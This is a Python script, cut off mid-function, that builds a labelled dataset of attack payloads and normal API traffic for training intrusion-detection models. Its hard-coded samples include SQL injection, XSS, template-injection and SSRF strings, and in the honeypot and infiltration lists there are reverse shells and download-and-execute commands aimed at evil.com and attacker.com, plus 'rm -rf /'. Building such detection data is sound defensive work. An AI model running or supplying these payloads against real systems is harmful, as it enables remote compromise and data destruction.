#!/usr/bin/env python3
"""
Hybrid Attack Dataset Builder
Creates a comprehensive dataset combining synthetic payloads, real-world attack traces,
honeypot logs, and legitimate traffic for ML model training.
"""

import os
import re
import csv
import json
import random
import requests
import pandas as pd
import numpy as np
from pathlib import Path
from typing import List, Dict, Tuple, Set
from datetime import datetime, timedelta
import hashlib

class HybridAttackDatasetBuilder:
    def __init__(self):
        self.all_payloads = []
        self.base_path = Path('/workspaces/codespaces-blank')
        
        # Severity and MITRE mappings
        self.severity_mapping = {
            'SQL Injection': 'Critical',
            'Healthcare SQL Injection': 'Critical',
            'Command Injection': 'Critical',
            'Brute Force': 'Critical',
            'Authentication Bypass': 'Critical',
            'Remote Code Execution': 'Critical',
            'Race Condition': 'Medium',
            'Duplicate Transaction': 'Low',
            'IDOR': 'Medium',
            'Insecure Direct Object References': 'Medium',
            'SSRF': 'High',
            'Server Side Request Forgery': 'High',
            'Path Traversal': 'High',
            'Directory Traversal': 'High',
            'XSS': 'Medium',
            'Cross-Site Scripting': 'Medium',
            'API Abuse': 'Medium',
            'Normal': 'Legit',
            'Normal Query': 'Legit',
            'CSRF': 'Medium',
            'Cross-Site Request Forgery': 'Medium',
            'XXE': 'High',
            'XML External Entity': 'High',
            'SSTI': 'High',
            'Server Side Template Injection': 'High',
            'NoSQL Injection': 'Critical',
            'LDAP Injection': 'High',
            'XPATH Injection': 'High',
            'File Inclusion': 'High',
            'Insecure Deserialization': 'Critical',
            'Open Redirect': 'Medium',
            'CRLF Injection': 'Medium',
            'CSV Injection': 'Medium',
            'LaTeX Injection': 'Medium',
            'Upload Insecure Files': 'High',
            'Prototype Pollution': 'Medium',
            'Mass Assignment': 'Medium',
            'Kerberos Attack': 'High',
            'LDAP Attack': 'High',
            'SMB Attack': 'High',
            'RDP Attack': 'High',
            'SSH Brute Force': 'Critical',
            'Telnet Attack': 'High',
            'Malware': 'Critical',
            'Exploit': 'Critical',
            'DoS': 'High',
            'DDoS': 'High',
            'Infiltration': 'High',
            'Botnet': 'Critical'
        }
        
        self.mitre_mapping = {
            'SQL Injection': 'T1190',
            'Healthcare SQL Injection': 'T1190',
            'Command Injection': 'T1059',
            'Brute Force': 'T1110',
            'Authentication Bypass': 'T1078',
            'Remote Code Execution': 'T1059',
            'Race Condition': 'T1499',
            'Duplicate Transaction': 'T1499',
            'IDOR': 'T1078',
            'Insecure Direct Object References': 'T1078',
            'SSRF': 'T1189',
            'Server Side Request Forgery': 'T1189',
            'Path Traversal': 'T1083',
            'Directory Traversal': 'T1083',
            'XSS': 'T1059.007',
            'Cross-Site Scripting': 'T1059.007',
            'API Abuse': 'T1106',
            'Normal': 'T0000',
            'Normal Query': 'T0000',
            'CSRF': 'T1189',
            'Cross-Site Request Forgery': 'T1189',
            'XXE': 'T1190',
            'XML External Entity': 'T1190',
            'SSTI': 'T1059',
            'Server Side Template Injection': 'T1059',
            'NoSQL Injection': 'T1190',
            'LDAP Injection': 'T1190',
            'XPATH Injection': 'T1190',
            'File Inclusion': 'T1083',
            'Insecure Deserialization': 'T1190',
            'Open Redirect': 'T1189',
            'CRLF Injection': 'T1190',
            'CSV Injection': 'T1190',
            'LaTeX Injection': 'T1190',
            'Upload Insecure Files': 'T1083',
            'Prototype Pollution': 'T1190',
            'Mass Assignment': 'T1190',
            'Kerberos Attack': 'T1558',
            'LDAP Attack': 'T1087',
            'SMB Attack': 'T1021.002',
            'RDP Attack': 'T1021.001',
            'SSH Brute Force': 'T1110.001',
            'Telnet Attack': 'T1021',
            'Malware': 'T1055',
            'Exploit': 'T1190',
            'DoS': 'T1499',
            'DDoS': 'T1499.004',
            'Infiltration': 'T1566',
            'Botnet': 'T1071'
        }

    def clean_payload(self, raw_input: str) -> str:
        """Extract clean payload from API requests or logs"""
        if not raw_input:
            return ""
            
        # Remove API endpoint prefixes
        payload = re.sub(r'^(GET|POST|PUT|DELETE|PATCH|HEAD|OPTIONS)\s+', '', raw_input, flags=re.IGNORECASE)
        payload = re.sub(r'^https?://[^/]+', '', payload)
        payload = re.sub(r'^/api/[^?]*\?', '', payload)
        payload = re.sub(r'^/[^?]*\?[^=]*=', '', payload)
        payload = re.sub(r'^\w+://[^/]+/', '', payload)
        
        # Extract parameter values and malicious content
        if '=' in payload:
            # Extract value part after =
            parts = payload.split('=', 1)
            if len(parts) > 1:
                payload = parts[1]
        
        # Remove common prefixes
        payload = re.sub(r'^\w+\s*[:=]\s*', '', payload)
        payload = re.sub(r'^[\w\-_]+\s*=\s*', '', payload)
        
        # URL decode
        payload = payload.replace('%20', ' ').replace('%27', "'").replace('%22', '"')
        payload = payload.replace('%3C', '<').replace('%3E', '>').replace('%2F', '/')
        
        # Clean up
        payload = payload.strip()
        
        return payload

    def determine_signature(self, payload: str, attack_type: str) -> str:
        """Determine signature based on payload content and attack type"""
        if not payload:
            return 'Unknown'
            
        payload_lower = payload.lower()
        
        # Pattern-based detection
        if any(x in payload_lower for x in ['union', 'select', 'insert', 'update', 'delete', 'drop', "' or ", "' and ", '--', '#']):
            return 'SQLi'
        elif any(x in payload_lower for x in ['<script', 'javascript:', 'alert(', 'prompt(', 'confirm(', 'document.', 'window.', 'location.']):
            return 'XSS'
        elif any(x in payload_lower for x in ['file://', 'ftp://', 'ldap://', 'dict://', 'gopher://', 'data:', 'http://localhost', 'http://127.0.0.1']):
            return 'SSRF'
        elif any(x in payload_lower for x in ['../', '..%', 'etc/', 'proc/', 'windows/', 'system32']):
            return 'Traversal'
        elif any(x in payload_lower for x in ['||', '&&', ';', 'cmd=', 'exec(', 'system(', '`', '$(']):
            return 'CMDi'
        elif any(x in payload_lower for x in ['{{', '}}', '{%', '%}', '${', '<%', '%>', '#{']):
            return 'SSTI'
        elif any(x in payload_lower for x in ['password', 'admin', 'root:', 'user:', 'login']):
            return 'BruteForce'
        elif any(x in payload_lower for x in ['user_id=0', 'id=0', 'uid=0', 'account_id=0']):
            return 'IDOR'
        else:
            # Map attack types to signatures
            type_mapping = {
                'SQL Injection': 'SQLi',
                'Healthcare SQL Injection': 'SQLi',
                'Cross-Site Scripting': 'XSS',
                'XSS': 'XSS',
                'Server Side Request Forgery': 'SSRF',
                'SSRF': 'SSRF',
                'Directory Traversal': 'Traversal',
                'Path Traversal': 'Traversal',
                'Command Injection': 'CMDi',
                'Insecure Direct Object References': 'IDOR',
                'IDOR': 'IDOR',
                'NoSQL Injection': 'NoSQLi',
                'LDAP Injection': 'LDAPi',
                'XPATH Injection': 'XPATHi',
                'XXE Injection': 'XXE',
                'XML External Entity': 'XXE',
                'Server Side Template Injection': 'SSTI',
                'Cross-Site Request Forgery': 'CSRF',
                'File Inclusion': 'FileInc',
                'Upload Insecure Files': 'FileUpload',
                'Open Redirect': 'OpenRedir',
                'CRLF Injection': 'CRLF',
                'CSV Injection': 'CSVi',
                'LaTeX Injection': 'LaTeXi',
                'Prototype Pollution': 'ProtoPoll',
                'Mass Assignment': 'MassAssign',
                'Brute Force': 'BruteForce',
                'SSH Brute Force': 'BruteForce',
                'Kerberos Attack': 'Kerberos',
                'LDAP Attack': 'LDAP',
                'SMB Attack': 'SMB',
                'RDP Attack': 'RDP',
                'Malware': 'Malware',
                'Exploit': 'Exploit',
                'DoS': 'DoS',
                'DDoS': 'DDoS',
                'Normal': 'Legit',
                'Normal Query': 'Legit'
            }
            return type_mapping.get(attack_type, 'Unknown')

    def load_existing_datasets(self):
        """Load existing payload datasets"""
        print("Loading existing datasets...")
        
        # Load payload_dataset.csv
        if (self.base_path / 'payload_dataset.csv').exists():
            df = pd.read_csv(self.base_path / 'payload_dataset.csv')
            print(f"Loaded {len(df)} payloads from payload_dataset.csv")
            
            for _, row in df.iterrows():
                self.all_payloads.append({
                    'Payload': row['Payload'],
                    'Signature': row['Signature'],
                    'AttackType': row['AttackType'],
                    'Severity': row['Severity'],
                    'MITRE_Technique': row['MITRE_Technique'],
                    'Label': row['Label'],
                    'Description': row['Description'],
                    'Source': 'existing_synthetic'
                })
        
        # Load api_attack_production.csv and convert to payload_dataset format
        if (self.base_path / 'api_attack_production.csv').exists():
            df = pd.read_csv(self.base_path / 'api_attack_production.csv')
            print(f"Loaded {len(df)} entries from api_attack_production.csv")
            
            for _, row in df.iterrows():
                # Extract clean payload
                clean_payload = self.clean_payload(row['Payload'])
                if not clean_payload or len(clean_payload) < 2:
                    continue
                
                # Determine signature
                signature = self.determine_signature(clean_payload, row['AttackType'])
                
                # Map severity and MITRE
                severity = self.severity_mapping.get(row['AttackType'], 'Medium')
                mitre_tech = self.mitre_mapping.get(row['AttackType'], 'T1190')
                
                # Handle 'None' MITRE techniques
                if row['MITRE_Technique'] and row['MITRE_Technique'] != 'None':
                    mitre_tech = row['MITRE_Technique']
                
                self.all_payloads.append({
                    'Payload': clean_payload,
                    'Signature': signature,
                    'AttackType': row['AttackType'],
                    'Severity': severity,
                    'MITRE_Technique': mitre_tech,
                    'Label': row['Label'],
                    'Description': row['Description'],
                    'Source': 'api_production'
                })

    def clone_security_repositories(self):
        """Clone additional security repositories for more comprehensive coverage"""
        print("Cloning additional security repositories...")
        
        repos = [
            ('https://github.com/fuzzdb-project/fuzzdb.git', 'fuzzdb'),
            ('https://github.com/danielmiessler/SecLists.git', 'seclists'),
            ('https://github.com/PayloadAllTheThings/PayloadAllTheThings.git', 'payloads_mirror')
        ]
        
        repo_dir = self.base_path / 'security_repos'
        repo_dir.mkdir(exist_ok=True)
        
        for repo_url, repo_name in repos:
            target_dir = repo_dir / repo_name
            if not target_dir.exists():
                try:
                    print(f"Cloning {repo_name}...")
                    os.system(f"cd {repo_dir} && git clone --depth 1 {repo_url} {repo_name}")
                except Exception as e:
                    print(f"Failed to clone {repo_name}: {e}")

    def extract_fuzzdb_payloads(self):
        """Extract payloads from FuzzDB repository"""
        print("Extracting FuzzDB payloads...")
        
        fuzzdb_path = self.base_path / 'security_repos' / 'fuzzdb'
        if not fuzzdb_path.exists():
            print("FuzzDB not found, skipping...")
            return
        
        # FuzzDB categories and their mappings
        fuzzdb_mappings = {
            'attack/sql-injection': ('SQL Injection', 'SQLi'),
            'attack/xss': ('Cross-Site Scripting', 'XSS'),
            'attack/server-side-include': ('Server Side Include', 'SSI'),
            'attack/ldap': ('LDAP Injection', 'LDAPi'),
            'attack/xpath': ('XPATH Injection', 'XPATHi'),
            'attack/os-cmd-execution': ('Command Injection', 'CMDi'),
            'attack/path-traversal': ('Directory Traversal', 'Traversal'),
            'attack/http-protocol': ('HTTP Protocol Attack', 'HTTP'),
            'bruteforce/passwords': ('Brute Force', 'BruteForce'),
            'bruteforce/usernames': ('Brute Force', 'BruteForce')
        }
        
        for category, (attack_type, signature) in fuzzdb_mappings.items():
            category_path = fuzzdb_path / category
            if category_path.exists():
                for file_path in category_path.rglob('*.txt'):
                    try:
                        with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
                            for line in f:
                                payload = line.strip()
                                if payload and len(payload) > 1 and len(payload) < 500:
                                    self.all_payloads.append({
                                        'Payload': payload,
                                        'Signature': signature,
                                        'AttackType': attack_type,
                                        'Severity': self.severity_mapping.get(attack_type, 'Medium'),
                                        'MITRE_Technique': self.mitre_mapping.get(attack_type, 'T1190'),
                                        'Label': 'Malicious',
                                        'Description': f'{attack_type} payload from FuzzDB',
                                        'Source': 'fuzzdb'
                                    })
                    except Exception as e:
                        print(f"Error reading {file_path}: {e}")

    def extract_seclists_payloads(self):
        """Extract payloads from SecLists repository"""
        print("Extracting SecLists payloads...")
        
        seclists_path = self.base_path / 'security_repos' / 'seclists'
        if not seclists_path.exists():
            print("SecLists not found, skipping...")
            return
        
        # SecLists categories
        seclists_mappings = {
            'Fuzzing/SQLi': ('SQL Injection', 'SQLi'),
            'Fuzzing/XSS': ('Cross-Site Scripting', 'XSS'),
            'Fuzzing/SSRF': ('Server Side Request Forgery', 'SSRF'),
            'Fuzzing/command-injection': ('Command Injection', 'CMDi'),
            'Fuzzing/path-traversal': ('Directory Traversal', 'Traversal'),
            'Passwords/Common-Credentials': ('Brute Force', 'BruteForce'),
            'Usernames': ('Brute Force', 'BruteForce')
        }
        
        for category, (attack_type, signature) in seclists_mappings.items():
            category_path = seclists_path / category
            if category_path.exists():
                for file_path in category_path.rglob('*.txt'):
                    if file_path.stat().st_size > 100000:  # Skip very large files
                        continue
                    try:
                        with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
                            for line in f:
                                payload = line.strip()
                                if payload and len(payload) > 1 and len(payload) < 200:
                                    self.all_payloads.append({
                                        'Payload': payload,
                                        'Signature': signature,
                                        'AttackType': attack_type,
                                        'Severity': self.severity_mapping.get(attack_type, 'Medium'),
                                        'MITRE_Technique': self.mitre_mapping.get(attack_type, 'T1190'),
                                        'Label': 'Malicious',
                                        'Description': f'{attack_type} payload from SecLists',
                                        'Source': 'seclists'
                                    })
                    except Exception as e:
                        print(f"Error reading {file_path}: {e}")

    def generate_honeypot_simulated_logs(self):
        """Generate simulated honeypot logs (Cowrie, Dionaea, T-Pot style)"""
        print("Generating simulated honeypot attack logs...")
        
        # Cowrie (SSH/Telnet) style attacks
        cowrie_attacks = [
            ("admin", "admin", "SSH Brute Force"),
            ("root", "123456", "SSH Brute Force"),
            ("pi", "raspberry", "SSH Brute Force"),
            ("ubuntu", "ubuntu", "SSH Brute Force"),
            ("test", "test", "SSH Brute Force"),
            ("guest", "guest", "SSH Brute Force"),
            ("oracle", "oracle", "SSH Brute Force"),
            ("postgres", "postgres", "SSH Brute Force"),
            ("mysql", "mysql", "SSH Brute Force"),
            ("administrator", "password", "SSH Brute Force"),
            ("wget http://malicious.com/shell.sh", "", "Command Injection"),
            ("curl -o /tmp/malware http://evil.com/payload", "", "Command Injection"),
            ("nc -e /bin/sh attacker.com 4444", "", "Command Injection"),
            ("python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"attacker.com\",4444));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call([\"/bin/sh\",\"-i\"]);'", "", "Command Injection"),
            ("rm -rf / --no-preserve-root", "", "Command Injection"),
            ("cat /etc/passwd", "", "Command Injection"),
            ("ls -la /home/", "", "Command Injection"),
            ("whoami && id", "", "Command Injection"),
            ("uname -a", "", "Command Injection"),
            ("ps aux", "", "Command Injection")
        ]
        
        for username, password, attack_type in cowrie_attacks:
            if password:
                payload = f"{username}:{password}"
            else:
                payload = username
            
            signature = self.determine_signature(payload, attack_type)
            
            self.all_payloads.append({
                'Payload': payload,
                'Signature': signature,
                'AttackType': attack_type,
                'Severity': self.severity_mapping.get(attack_type, 'Critical'),
                'MITRE_Technique': self.mitre_mapping.get(attack_type, 'T1110'),
                'Label': 'Malicious',
                'Description': f'{attack_type} from simulated honeypot',
                'Source': 'honeypot_sim'
            })
        
        # Dionaea style malware/exploit payloads
        dionaea_attacks = [
            ("\\x90\\x90\\x90\\x90AAAA", "Exploit", "Buffer overflow shellcode"),
            ("AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA\\x08\\x04\\x02\\x01", "Exploit", "Stack overflow attempt"),
            ("GET /shell.php HTTP/1.1", "Malware", "Web shell access attempt"),
            ("POST /upload.php", "Malware", "Malware upload attempt"),
            ("\\x00\\x00\\x00\\x00\\x90\\x90\\x90\\x90", "Exploit", "NOP sled exploitation"),
            ("cmd.exe /c echo vulnerable", "Command Injection", "Windows command injection"),
            ("/bin/sh -c id", "Command Injection", "Unix command injection"),
            ("powershell.exe -exec bypass -nop -w hidden", "Command Injection", "PowerShell injection")
        ]
        
        for payload, attack_type, description in dionaea_attacks:
            signature = self.determine_signature(payload, attack_type)
            
            self.all_payloads.append({
                'Payload': payload,
                'Signature': signature,
                'AttackType': attack_type,
                'Severity': self.severity_mapping.get(attack_type, 'Critical'),
                'MITRE_Technique': self.mitre_mapping.get(attack_type, 'T1055'),
                'Label': 'Malicious',
                'Description': description,
                'Source': 'honeypot_sim'
            })

    def generate_pentesting_lab_payloads(self):
        """Generate payloads as if extracted from pentesting labs"""
        print("Generating pentesting lab attack payloads...")
        
        # DVWA style payloads
        dvwa_payloads = [
            ("1' OR '1'='1", "SQL Injection", "DVWA SQL injection"),
            ("1' UNION SELECT user,password FROM users#", "SQL Injection", "DVWA user enumeration"),
            ("<script>alert('DVWA XSS')</script>", "Cross-Site Scripting", "DVWA XSS"),
            ("../../../etc/passwd", "Directory Traversal", "DVWA path traversal"),
            ("| cat /etc/passwd", "Command Injection", "DVWA command injection"),
            ("../../../../../../etc/passwd%00", "Directory Traversal", "DVWA null byte injection"),
            ("'; DROP TABLE users; --", "SQL Injection", "DVWA destructive SQL"),
            ("<img src=x onerror=alert('DVWA')>", "Cross-Site Scripting", "DVWA image XSS")
        ]
        
        # OWASP Juice Shop style payloads
        juice_shop_payloads = [
            ("admin@juice-sh.op'--", "SQL Injection", "Juice Shop admin bypass"),
            ("' UNION SELECT * FROM Users--", "SQL Injection", "Juice Shop user data extraction"),
            ("<iframe src=javascript:alert('Juice')>", "Cross-Site Scripting", "Juice Shop iframe XSS"),
            ("http://localhost:3000/redirect?to=http://evil.com", "Open Redirect", "Juice Shop redirect"),
            ("{{7*7}}", "Server Side Template Injection", "Juice Shop SSTI"),
            ("file:///etc/passwd", "Server Side Request Forgery", "Juice Shop SSRF"),
            ("../../../package.json", "Directory Traversal", "Juice Shop file access")
        ]
        
        # Metasploitable style payloads
        metasploitable_payloads = [
            ("admin:admin", "Brute Force", "Metasploitable default credentials"),
            ("msfadmin:msfadmin", "Brute Force", "Metasploitable service account"),
            ("user:user", "Brute Force", "Metasploitable weak credentials"),
            ("postgres:", "Brute Force", "Metasploitable empty password"),
            ("mysql:mysql", "Brute Force", "Metasploitable database access"),
            ("tomcat:tomcat", "Brute Force", "Metasploitable application server"),
            ("distccd", "Command Injection", "Metasploitable distcc exploit"),
            ("samba", "SMB Attack", "Metasploitable Samba exploit")
        ]
        
        # Hackazon style payloads
        hackazon_payloads = [
            ("1' AND (SELECT COUNT(*) FROM users) > 0--", "SQL Injection", "Hackazon blind SQL injection"),
            ("admin' OR '1'='1' ORDER BY password--", "SQL Injection", "Hackazon admin enumeration"),
            ("<script>document.cookie='sessionid=hacked'</script>", "Cross-Site Scripting", "Hackazon session hijacking"),
            ("javascript:alert(document.domain)", "Cross-Site Scripting", "Hackazon DOM XSS"),
            ("../../app/config/database.yml", "Directory Traversal", "Hackazon config access"),
            ("{{config.items()}}", "Server Side Template Injection", "Hackazon template injection")
        ]
        
        all_lab_payloads = dvwa_payloads + juice_shop_payloads + metasploitable_payloads + hackazon_payloads
        
        for payload, attack_type, description in all_lab_payloads:
            signature = self.determine_signature(payload, attack_type)
            
            self.all_payloads.append({
                'Payload': payload,
                'Signature': signature,
                'AttackType': attack_type,
                'Severity': self.severity_mapping.get(attack_type, 'Medium'),
                'MITRE_Technique': self.mitre_mapping.get(attack_type, 'T1190'),
                'Label': 'Malicious',
                'Description': description,
                'Source': 'pentesting_labs'
            })

    def generate_tool_based_payloads(self):
        """Generate payloads simulating tool outputs (SQLmap, Hydra, BurpSuite, wfuzz)"""
        print("Generating tool-based attack payloads...")
        
        # SQLmap style payloads (tuples)
        sqlmap_payloads = [
            ("1 AND (SELECT * FROM (SELECT COUNT(*),CONCAT(VERSION(),FLOOR(RAND(0)*2))x FROM INFORMATION_SCHEMA.TABLES GROUP BY x)a)", "SQL Injection"),
            ("1' AND (SELECT 2*(IF((SELECT * FROM (SELECT COUNT(*),CONCAT(VERSION(),FLOOR(RAND(0)*2))x FROM INFORMATION_SCHEMA.TABLES GROUP BY x)a), 8446744073709551610, 8446744073709551610))) AND 'QtHD'='QtHD", "SQL Injection"),
            ("1' UNION ALL SELECT NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL#", "SQL Injection"),
            ("1' AND (SELECT 9349 FROM(SELECT COUNT(*),CONCAT(0x7178786271,(SELECT (ELT(9349=9349,1))),0x7176766a71,FLOOR(RAND(0)*2))x FROM INFORMATION_SCHEMA.PLUGINS GROUP BY x)a) AND 'ciqM'='ciqM", "SQL Injection"),
            ("1' UNION ALL SELECT CONCAT(0x7178786271,0x41444a5571654150684a,0x7176766a71)#", "SQL Injection")
        ]
        
        # Hydra style brute force payloads (tuples)
        hydra_payloads = [
            ("admin:password123", "Brute Force"),
            ("root:toor", "Brute Force"),
            ("administrator:admin123", "Brute Force"),
            ("user:password", "Brute Force"),
            ("guest:guest123", "Brute Force"),
            ("test:test123", "Brute Force"),
            ("demo:demo123", "Brute Force"),
            ("service:service123", "Brute Force"),
            ("backup:backup123", "Brute Force"),
            ("support:support123", "Brute Force")
        ]
        
        # BurpSuite Intruder style payloads (tuples)
        burp_payloads = [
            ("<script>alert(31337)</script>", "Cross-Site Scripting"),
            ("javascript:alert(document.domain)", "Cross-Site Scripting"),
            ("\"><script>alert(String.fromCharCode(88,83,83))</script>", "Cross-Site Scripting"),
            ("'><script>alert('XSS')</script>", "Cross-Site Scripting"),
            ("</script><script>alert('XSS')</script>", "Cross-Site Scripting"),
            ("../../../../../../etc/passwd", "Directory Traversal"),
            ("..\\..\\..\\..\\..\\..\\windows\\system32\\drivers\\etc\\hosts", "Directory Traversal"),
            ("....//....//....//etc/passwd", "Directory Traversal"),
            ("file:///etc/passwd", "Server Side Request Forgery"),
            ("http://localhost:22", "Server Side Request Forgery"),
            ("gopher://127.0.0.1:25/_HELO", "Server Side Request Forgery")
        ]
        
        # wfuzz style payloads (tuples)
        wfuzz_payloads = [
            ("{{7*7}}", "Server Side Template Injection"),
            ("${7*7}", "Server Side Template Injection"),
            ("<%=7*7%>", "Server Side Template Injection"),
            ("#{{7*7}}", "Server Side Template Injection"),
            ("@{7*7}", "Server Side Template Injection"),
            ("${T(java.lang.Runtime).getRuntime().exec('cat /etc/passwd')}", "Server Side Template Injection"),
            ("{{config.items()}}", "Server Side Template Injection"),
            ("${self.__init__.__globals__['sys'].modules['os'].popen('id').read()}", "Server Side Template Injection")
        ]
        
        all_tool_payloads = [
            (sqlmap_payloads, 'sqlmap'),
            (hydra_payloads, 'hydra'),
            (burp_payloads, 'burpsuite'),
            (wfuzz_payloads, 'wfuzz')
        ]
        
        for payloads, tool in all_tool_payloads:
            for item in payloads:
                if isinstance(item, tuple) and len(item) == 2:
                    payload, attack_type = item
                else:
                    payload = str(item)
                    attack_type = "Unknown"
                
                signature = self.determine_signature(payload, attack_type)
                
                self.all_payloads.append({
                    'Payload': payload,
                    'Signature': signature,
                    'AttackType': attack_type,
                    'Severity': self.severity_mapping.get(attack_type, 'Medium'),
                    'MITRE_Technique': self.mitre_mapping.get(attack_type, 'T1190'),
                    'Label': 'Malicious',
                    'Description': f'{attack_type} payload from {tool}',
                    'Source': f'tool_{tool}'
                })

    def generate_cicids_style_payloads(self):
        """Generate CICIDS 2017 style attack payloads"""
        print("Generating CICIDS-style attack payloads...")
        
        # DoS/DDoS style payloads
        dos_payloads = [
            ("GET / HTTP/1.1\\r\\nHost: target.com\\r\\n\\r\\n" * 1000, "DoS", "HTTP flood attack"),
            ("AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA", "DoS", "Buffer overflow DoS"),
            ("GET /" + "A" * 8192, "DoS", "Large request DoS"),
            ("POST / HTTP/1.1\\r\\nContent-Length: 999999999", "DoS", "Content-Length DoS"),
            ("GET /?q=" + "x" * 10000, "DoS", "Parameter flooding DoS")
        ]
        
        # Infiltration style payloads
        infiltration_payloads = [
            ("cmd.exe /c powershell.exe -nop -w hidden -c \"IEX ((new-object net.webclient).downloadstring('http://evil.com/a'))\"", "Infiltration", "PowerShell download and execute"),
            ("wget -O - http://evil.com/shell | sh", "Infiltration", "Shell download and execute"),
            ("curl -s http://evil.com/payload.sh | bash", "Infiltration", "Bash shell download"),
            ("python -c \"import urllib2; exec(urllib2.urlopen('http://evil.com/py').read())\"", "Infiltration", "Python remote execution"),
            ("echo 'evil.com' >> /etc/hosts", "Infiltration", "Hosts file modification")
        ]
        
        # Brute force style from CICIDS
        brute_force_payloads = [
            ("admin:admin", "Brute Force", "SSH brute force"),
            ("root:123456", "Brute Force", "SSH brute force"),
            ("user:password", "Brute Force", "FTP brute force"),
            ("administrator:password123", "Brute Force", "RDP brute force"),
            ("guest:guest", "Brute Force", "Telnet brute force"),
            ("test:test", "Brute Force", "MySQL brute force"),
            ("postgres:postgres", "Brute Force", "PostgreSQL brute force"),
            ("oracle:oracle", "Brute Force", "Oracle brute force")
        ]
        
        all_cicids_payloads = dos_payloads + infiltration_payloads + brute_force_payloads
        
        for payload_data in all_cicids_payloads:
            if len(payload_data) == 3:
                payload, attack_type, description = payload_data
            else:
                payload, attack_type = payload_data
                description = f"{attack_type} attack"
            
            signature = self.determine_signature(payload, attack_type)
            
            self.all_payloads.append({
                'Payload': payload,
                'Signature': signature,
                'AttackType': attack_type,
                'Severity': self.severity_mapping.get(attack_type, 'High'),
                'MITRE_Technique': self.mitre_mapping.get(attack_type, 'T1499'),
                'Label': 'Malicious',
                'Description': description,
                'Source': 'cicids_style'
            })

    def generate_legitimate_api_traffic(self):
        """Generate legitimate API traffic samples"""
        print("Generating legitimate API traffic...")
        
        # Normal API requests
        legitimate_requests = [
            ("GET /api/users", "Normal API request"),
            ("POST /api/auth/login", "Authentication request"),
            ("GET /api/products?category=electronics", "Product search"),
            ("PUT /api/user/profile", "Profile update"),
            ("DELETE /api/cart/item/123", "Cart management"),
            ("GET /api/orders?status=pending", "Order inquiry"),
            ("POST /api/reports/generate", "Report generation"),
            ("GET /api/health", "Health check"),
            ("GET /api/version", "Version check"),
            ("POST /api/feedback", "Feedback submission")
        ]
        
        # Normal parameters and values
        normal_data = [
            ("john_doe", "Normal username"),
            ("user@example.com", "Normal email"),
            ("Hello World", "Normal text"),
            ("product_id=123", "Normal product ID"),
            ("page=1", "Normal pagination"),
            ("limit=10", "Normal limit"),
            ("sort=name", "Normal sorting"),
            ("filter=active", "Normal filter"),
            ("search=laptop", "Normal search"),
            ("category=books", "Normal category"),
            ("status=completed", "Normal status"),
            ("type=premium", "Normal type"),
            ("date=2023-01-01", "Normal date"),
            ("quantity=5", "Normal quantity"),
            ("price=99.99", "Normal price")
        ]
        
        # JSON payloads
        json_payloads = [
            ('{"name": "John Doe", "email": "john@example.com"}', "Normal user data"),
            ('{"product": "laptop", "price": 999, "category": "electronics"}', "Normal product data"),
            ('{"query": "search term", "filters": {"category": "books"}}', "Normal search data"),
            ('{"page": 1, "limit": 10, "sort": "name"}', "Normal pagination data"),
            ('{"user_id": 123, "action": "view", "timestamp": "2023-01-01T12:00:00Z"}', "Normal activity data")
        ]
        
        all_legitimate = legitimate_requests + normal_data + json_payloads
        
        for payload, description in all_legitimate:
            # Clean the payload
            clean_payload = self.clean_payload(payload)
            if not clean_payload:
                clean_payload = payload
                
            self.all_payloads.append({
                'Payload': clean_payload,
                'Signature': 'Legit',
                'AttackType': 'Normal',
                'Severity': 'Legit',
                'MITRE_Technique': 'T0000',
                'Label': 'Legit',
                'Description': description,
                'Source': 'legitimate_api'
            })

    def generate_additional_attack_variants(self):
        """Generate additional attack variants for better coverage"""
        print("Generating additional attack variants...")
        
        # Advanced SQL injection variants
        advanced_sqli = [
            ("1' AND (SELECT * FROM (SELECT COUNT(*),CONCAT(VERSION(),FLOOR(RAND(0)*2))x FROM INFORMATION_SCHEMA.TABLES GROUP BY x)a) AND '1'='1", "SQL Injection"),
            ("1' AND (SELECT SUBSTRING(@@version,1,1))='5' AND '1'='1", "SQL Injection"),
            ("1' AND IF(1=1,SLEEP(5),0) AND '1'='1", "SQL Injection"),
            ("1'; WAITFOR DELAY '00:00:05'--", "SQL Injection"),
            ("1' AND (SELECT COUNT(*) FROM information_schema.tables)>0 AND '1'='1", "SQL Injection")
        ]
        
        # Advanced XSS variants
        advanced_xss = [
            ("<svg/onload=alert('XSS')>", "Cross-Site Scripting"),
            ("<img src=1 onerror=alert('XSS') style=display:none>", "Cross-Site Scripting"),
            ("<details open ontoggle=alert('XSS')>", "Cross-Site Scripting"),
            ("<marquee onstart=alert('XSS')>", "Cross-Site Scripting"),
            ("<video><source onerror=alert('XSS')>", "Cross-Site Scripting")
        ]
        
        # Advanced SSRF variants
        advanced_ssrf = [
            ("http://169.254.169.254/latest/meta-data/iam/security-credentials/", "Server Side Request Forgery"),
            ("http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token", "Server Side Request Forgery"),
            ("http://[::1]:22", "Server Side Request Forgery"),
            ("dict://127.0.0.1:11211/stats", "Server Side Request Forgery"),
            ("gopher://127.0.0.1:3306/_", "Server Side Request Forgery")
        ]
        
        # Advanced Command Injection variants
        advanced_cmdi = [
            ("; python -c \"import os; os.system('id')\"", "Command Injection"),
            ("| perl -e \"system('whoami')\"", "Command Injection"),
            ("&& ruby -e \"system('uname -a')\"", "Command Injection"),
            ("|| php -r \"system('ls -la');\"", "Command Injection"),
            ("`node -e \"require('child_process').exec('id')\"`", "Command Injection")
        ]
        
        all_advanced = advanced_sqli + advanced_xss + advanced_ssrf + advanced_cmdi
        
        for payload, attack_type in all_advanced:
            signature = self.determine_signature(payload, attack_type)
            
            self.all_payloads.append({
                'Payload': payload,
                'Signature': signature,
                'AttackType': attack_type,
                'Severity': self.severity_mapping.get(attack_type, 'Critical'),
                'MITRE_Technique': self.mitre_mapping.get(attack_type, 'T1190'),
                'Label': 'Malicious',
                'Description': f'Advanced {attack_type} variant',
                'Source': 'advanced_variants'
            })

    def deduplicate_and_clean(self):
        """Remove duplicates and clean the dataset"""
        print("Deduplicating and cleaning dataset...")
        
        # Remove duplicates based on payload content (case-insensitive)
        seen_payloads = set()
        unique_payloads = []
        
        for payload_data in self.all_payloads:
